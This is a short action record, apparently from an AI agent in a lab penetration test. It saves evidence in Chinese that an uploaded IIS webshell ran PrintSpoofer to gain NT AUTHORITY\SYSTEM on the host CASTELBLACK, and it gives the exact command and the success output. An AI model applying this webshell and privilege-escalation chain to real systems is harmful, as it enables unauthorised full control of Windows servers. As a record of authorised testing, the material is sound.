# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"CASTELBLACK（192.168.56.22）SYSTEM 验证：通过 IIS 上传页 webshell（/upload/shell.aspx）以 iis apppool\\defaultapppool 执行 C:\\shares\\all\\PrintSpoofer64.exe -c \"cmd /c whoami \u003e C:\\shares\\all\\sys22.txt\"，PrintSpoofer 返回 \"[+] Found privilege: SeImpersonatePrivilege / [+] CreateProcessAsUser() OK\"，回读 sys22.txt 内容为：\nnt authority\\system\n（hostname=castelblack）。含义：.22 已取得 NT AUTHORITY\\SYSTEM 权限，入口为 IIS 上传 webshell + SeImpersonate 提权。","identifier":"host22_system_proof","tool_name":"bash"}
```

